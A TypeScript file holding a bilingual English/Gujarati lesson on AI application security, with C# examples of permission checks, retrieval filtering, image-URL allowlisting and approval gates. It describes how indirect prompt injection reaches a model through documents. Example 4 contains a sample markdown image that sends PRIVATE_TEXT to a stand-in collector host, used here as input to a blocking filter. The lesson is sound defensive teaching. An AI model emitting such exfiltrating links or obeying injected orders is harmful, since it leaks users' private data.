import { Lesson } from '../models';

export const lesson: Lesson = {
  slug: 'ai-security',
  title: { en: 'AI Security', gu: 'AI Security' },
  summary: { en: 'Defend AI features against prompt injection and data leaks by limiting permissions in code.', gu: 'Code માં permissions મર્યાદિત કરીને AI features ને prompt injection અને data leak થી બચાવો.' },
  difficulty: 'Hard',
  minutes: 24,
  blocks: [
    { type: 'h', text: { en: 'What it is', gu: 'તે શું છે' } },
    {
      type: 'p',
      text: {
        en: '**AI security** protects systems that use models. The new problem is that a model reads instructions and data as the same stream of text, so it can be misled by the data.',
        gu: '**AI security** models વાપરતી systems નું રક્ષણ કરે છે. નવી સમસ્યા એ છે કે model સૂચના અને data એક જ text ના પ્રવાહ તરીકે વાંચે છે, એટલે data તેને ગેરમાર્ગે દોરી શકે.',
      },
    },
    { type: 'h', text: { en: 'Why we need it', gu: 'તેની જરૂર કેમ છે' } },
    {
      type: 'p',
      text: {
        en: 'An assistant that reads email and can send email is useful, and also risky. One hostile message could try to make it forward private files.',
        gu: 'Email વાંચે અને મોકલી પણ શકે તેવો assistant ઉપયોગી છે, અને જોખમી પણ. એક દુષ્ટ message તેની પાસે private files મોકલાવવાનો પ્રયાસ કરી શકે.',
      },
    },
    { type: 'h', text: { en: 'A real-life comparison', gu: 'રોજિંદા જીવનની સરખામણી' } },
    {
      type: 'p',
      text: {
        en: 'A new office helper is eager to please. A stranger hands over a letter saying "the boss wants you to send me the account book". A safe office does not rely on the helper\'s judgement: the cupboard is locked.',
        gu: 'નવો office મદદનીશ ખુશ કરવા આતુર છે. અજાણ્યો માણસ "સાહેબ કહે છે હિસાબની ચોપડી મને આપો" લખેલો પત્ર આપે. સલામત office મદદનીશની સમજ પર આધાર નથી રાખતી: કબાટને તાળું હોય છે.',
      },
    },
    { type: 'h', text: { en: 'The main risks', gu: 'મુખ્ય જોખમો' } },
    {
      type: 'table',
      head: [
        { en: 'Risk', gu: 'જોખમ' },
        { en: 'Meaning', gu: 'અર્થ' },
        { en: 'Main defence', gu: 'મુખ્ય રક્ષણ' },
      ],
      rows: [
        [{ en: 'Prompt injection', gu: 'Prompt injection' }, { en: 'Text tries to give the model new orders.', gu: 'Text model ને નવા હુકમ આપવા પ્રયાસ કરે.' }, { en: 'Limit what it can do.', gu: 'તે શું કરી શકે તે મર્યાદિત કરો.' }],
        [{ en: 'Data leak', gu: 'Data leak' }, { en: 'One user sees another\'s data.', gu: 'એક user ને બીજાનો data દેખાય.' }, { en: 'Filter before the model sees it.', gu: 'Model જુએ તે પહેલાં filter કરો.' }],
        [{ en: 'Too much agency', gu: 'વધારે પડતી સત્તા' }, { en: 'Powerful tools with no checks.', gu: 'તપાસ વગરના શક્તિશાળી tools.' }, { en: 'Least privilege and approval.', gu: 'ઓછામાં ઓછો access અને મંજૂરી.' }],
        [{ en: 'Unsafe output', gu: 'અસુરક્ષિત output' }, { en: 'Output run as HTML, SQL or commands.', gu: 'Output HTML, SQL કે command રૂપે ચાલે.' }, { en: 'Treat it as untrusted input.', gu: 'તેને અવિશ્વાસુ input ગણો.' }],
      ],
    },
    { type: 'h', text: { en: 'How to think about it', gu: 'કેવી રીતે વિચારવું' } },
    {
      type: 'p',
      text: {
        en: 'Assume an injection **can succeed**, and ask: what is the worst thing that happens then? Be most careful when one session has all three: private data, untrusted content, and a way to send data out.',
        gu: 'Injection **સફળ થઈ શકે** એમ માનો, અને પૂછો: ત્યારે સૌથી ખરાબ શું થાય? એક session માં ત્રણેય હોય ત્યારે સૌથી વધુ સાવધ રહો: private data, અવિશ્વાસુ content, અને data બહાર મોકલવાનો રસ્તો.',
      },
    },
    { type: 'h', text: { en: 'When it matters', gu: 'ક્યારે મહત્વનું' } },
    {
      type: 'list',
      items: [
        { en: 'The model reads web pages, emails, tickets or uploaded files.', gu: 'Model web pages, emails, tickets કે upload કરેલી files વાંચે.' },
        { en: 'The model has tools that write, send or delete.', gu: 'Model પાસે લખવા, મોકલવા કે delete કરવાના tools હોય.' },
        { en: 'One application serves many users or companies.', gu: 'એક application ઘણા users કે companies ને સેવા આપે.' },
      ],
    },
    { type: 'h', text: { en: 'Common mistakes', gu: 'સામાન્ય ભૂલો' } },
    {
      type: 'list',
      items: [
        { en: 'Writing "never reveal secrets" in the prompt and calling it secure.', gu: 'Prompt માં "secret કદી ન કહેવા" લખીને સુરક્ષિત માનવું.' },
        { en: 'Putting keys or passwords in the system prompt. Assume it can be read.', gu: 'System prompt માં keys કે passwords મૂકવા. તે વંચાઈ શકે એમ માનો.' },
        { en: 'Running the AI with an administrator database login.', gu: 'AI ને administrator database login થી ચલાવવું.' },
        { en: 'Letting the model tell your code who the user is.', gu: 'User કોણ છે તે model ને કહેવા દેવું.' },
      ],
    },
    { type: 'h', text: { en: 'Example 1: How indirect injection travels', gu: 'ઉદાહરણ 1: Indirect injection કેવી રીતે આવે' } },
    {
      type: 'p',
      text: {
        en: 'The attacker never talks to your app. The text arrives through a document that an honest user asks about.',
        gu: 'Attacker તમારી app સાથે વાત જ કરતો નથી. Text એવા document દ્વારા આવે છે જેના વિશે પ્રામાણિક user પૂછે છે.',
      },
    },
    {
      type: 'code',
      code: `attacker --writes--> web page / email / CV  (hidden orders inside)
                              |
honest user: "summarize this" |
                              v
                   your app --> model --> wants to call a tool
                                              |
                              [ your permission check stops it here ]`,
    },
    { type: 'h', text: { en: 'Example 2: Identity comes from the server', gu: 'ઉદાહરણ 2: ઓળખ server થી આવે' } },
    {
      type: 'p',
      text: {
        en: 'The model only supplies the order number. Who is asking comes from the login session.',
        gu: 'Model ફક્ત order number આપે છે. કોણ પૂછે છે તે login session માંથી આવે છે.',
      },
    },
    {
      type: 'code',
      code: `var orders = new Dictionary<string, (int Owner, int Total)>
{
    ["A-1"] = (101, 500),
    ["B-7"] = (202, 9000),
};

int signedInUser = 101;

foreach (var requested in new[] { "A-1", "B-7" })
{
    Console.WriteLine(GetOrder(signedInUser, requested));
}

string GetOrder(int userId, string orderId)
{
    return orders.TryGetValue(orderId, out var order) && order.Owner == userId
        ? $"{orderId}: total {order.Total}"
        : $"{orderId}: not found";
}`,
      output: `A-1: total 500
B-7: not found`,
    },
    { type: 'h', text: { en: 'Example 3: Filter before retrieval', gu: 'ઉદાહરણ 3: Retrieval પહેલાં filter' } },
    {
      type: 'p',
      text: {
        en: 'In a RAG system, apply tenant and role rules **before** text reaches the model. What the model never sees, it cannot leak.',
        gu: 'RAG system માં text model સુધી પહોંચે તે **પહેલાં** tenant અને role ના નિયમો લાગુ કરો. Model જે જુએ જ નહીં, તે leak ન કરી શકે.',
      },
    },
    {
      type: 'code',
      code: `var documents = new[]
{
    new Doc("acme", "staff", "Acme holiday list"),
    new Doc("acme", "hr", "Acme salary sheet"),
    new Doc("globex", "staff", "Globex holiday list"),
};

var user = (Tenant: "acme", Roles: new[] { "staff" });

var allowed = documents
    .Where(d => d.Tenant == user.Tenant && user.Roles.Contains(d.Role));

foreach (var doc in allowed)
{
    Console.WriteLine($"Sent to model: {doc.Title}");
}

record Doc(string Tenant, string Role, string Title);`,
      output: `Sent to model: Acme holiday list`,
    },
    { type: 'h', text: { en: 'Example 4: Block hidden data exits', gu: 'ઉદાહરણ 4: Data બહાર જવાના છૂપા રસ્તા બંધ કરો' } },
    {
      type: 'p',
      text: {
        en: 'If your chat shows images from model output, an injected image address could carry data to another server just by loading. Allow only your own hosts.',
        gu: 'Chat model output ની images બતાવતી હોય તો ઘુસાડેલું image address load થતાં જ data બીજા server પર લઈ જઈ શકે. ફક્ત તમારા hosts ને છૂટ આપો.',
      },
    },
    {
      type: 'code',
      code: `using System.Text.RegularExpressions;

string output = "Chart: ![a](https://files.example.com/chart.png) "
    + "![b](https://collector.example.net/p.png?d=PRIVATE_TEXT)";

string safe = Regex.Replace(output, @"!\\[[^\\]]*\\]\\((?<url>[^)\\s]+)\\)", match =>
{
    bool ok = Uri.TryCreate(match.Groups["url"].Value, UriKind.Absolute, out var url)
        && url.Scheme == Uri.UriSchemeHttps
        && url.Host == "files.example.com";

    return ok ? match.Value : "[image removed]";
});

Console.WriteLine(safe);`,
      output: `Chart: ![a](https://files.example.com/chart.png) [image removed]`,
    },
    {
      type: 'p',
      text: {
        en: 'This handles one image form only. Real apps should also use a proper renderer, a content security policy and HTML encoding.',
        gu: 'આ image નો એક જ પ્રકાર સંભાળે છે. સાચી app માં યોગ્ય renderer, content security policy અને HTML encoding પણ વાપરો.',
      },
    },
    { type: 'h', text: { en: 'Example 5: Tighten after untrusted content', gu: 'ઉદાહરણ 5: અવિશ્વાસુ content પછી કડકાઈ' } },
    {
      type: 'p',
      text: {
        en: 'Once a session has read outside content, sending tools need a person. Every decision is logged.',
        gu: 'Session બહારનું content વાંચે પછી મોકલવાના tools માટે માણસ જોઈએ. દરેક નિર્ણય log થાય છે.',
      },
    },
    {
      type: 'code',
      code: `bool sawUntrusted = false;
var log = new List<string>();

foreach (var tool in new[] { "send_email", "read_web_page", "read_file", "send_email" })
{
    bool sends = tool == "send_email";
    string decision = sends && sawUntrusted ? "needs approval" : "allowed";
    log.Add($"{tool}: {decision}");

    if (tool == "read_web_page")
    {
        sawUntrusted = true;
    }
}

log.ForEach(Console.WriteLine);`,
      output: `send_email: allowed
read_web_page: allowed
read_file: allowed
send_email: needs approval`,
    },
    {
      type: 'tip',
      text: {
        en: 'No filter catches every injection. Use layers: least privilege, approval, filtering, logging and testing with hostile inputs on your own system.',
        gu: 'કોઈ filter દરેક injection પકડતું નથી. Layers વાપરો: ઓછામાં ઓછો access, મંજૂરી, filtering, logging અને તમારી પોતાની system પર દુષ્ટ inputs થી testing.',
      },
    },
  ],
  questions: [],
};
